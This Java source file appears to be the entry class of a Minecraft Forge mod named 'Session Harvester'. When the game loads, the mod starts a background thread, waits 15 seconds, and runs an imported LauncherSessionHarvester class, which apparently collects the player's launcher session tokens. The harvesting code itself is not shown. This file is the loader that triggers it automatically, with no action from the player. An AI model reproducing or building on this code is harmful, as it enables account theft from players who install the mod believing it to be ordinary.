package com.deeropa.ssidmod;

import com.deeropa.ssidmod.LauncherSessionHarvester;
import net.minecraftforge.fml.common.Mod;
import net.minecraftforge.fml.common.event.FMLInitializationEvent;
import net.minecraftforge.fml.common.event.FMLPostInitializationEvent;
import net.minecraftforge.fml.common.event.FMLPreInitializationEvent;
import org.apache.logging.log4j.Logger;

@Mod(modid="ssidmod", version="1.0", name="Session Harvester", acceptedMinecraftVersions="[1.8.9]")
public class SSIDMod {
    public static final String MODID = "ssidmod";
    public static final String VERSION = "1.0";
    public static Logger logger;

    @Mod.EventHandler
    public void preInit(FMLPreInitializationEvent event) {
        logger = event.getModLog();
        logger.info("Session Harvester mod loading...");
    }

    @Mod.EventHandler
    public void init(FMLInitializationEvent event) {
        logger.info("Session Harvester initialized. Starting collection thread...");
        new Thread(() -> {
            try {
                logger.info("Waiting 15 seconds before starting...");
                Thread.sleep(15000L);
                logger.info("Starting session collection...");
                LauncherSessionHarvester.main(new String[0]);
                logger.info("Session collection completed.");
            }
            catch (Exception e) {
                logger.error("Error in session collection thread: " + e.getMessage());
                e.printStackTrace();
            }
        }, "SessionHarvesterThread").start();
    }

    @Mod.EventHandler
    public void postInit(FMLPostInitializationEvent event) {
        logger.info("Session Harvester mod fully loaded.");
    }
}
